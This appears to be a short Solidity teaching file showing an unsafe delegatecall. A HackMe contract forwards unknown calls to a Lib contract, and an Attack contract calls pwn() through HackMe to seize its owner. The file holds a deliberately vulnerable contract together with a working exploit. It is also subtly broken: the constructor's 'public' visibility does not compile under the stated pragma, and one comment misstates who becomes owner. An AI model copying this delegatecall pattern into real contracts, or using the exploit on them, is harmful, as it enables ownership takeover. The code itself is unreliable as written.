// SPDX-License-Identifier: MIT
pragma solidity ^0.8.30;
//Example of unsafe delegatecall when it preserves context
contract HackMe{
	address public owner;
	Lib public lib;


    bytes public hackMeData = msg.data;

	constructor(Lib _lib) public{ 
        //Owner is set to Attack address
		owner = msg.sender;
		lib = Lib(_lib);
	}
    //The function call from Attack triggers fallback function(as pwn() doesn't exist inside HackMe)
    //Lib address executes its code via delgatecall using HackMe's storage
	fallback() external payable{
		address(lib).delegatecall(msg.data);
	}
}

contract Lib{
	address public owner;
    //pwn() fn updates owner state variable to Attack which is set using HackMe context
	function pwn() public{
		owner = msg.sender;
	}
}

contract Attack{
	HackMe hackMe;
	constructor(HackMe _hackMe){
		hackMe = _hackMe;
	}

	function attack() public{
        //Attack contract use call() to call a non-existing function in HackMe contract
		address(hackMe).call(abi.encodeWithSignature("pwn()"));
	}
}
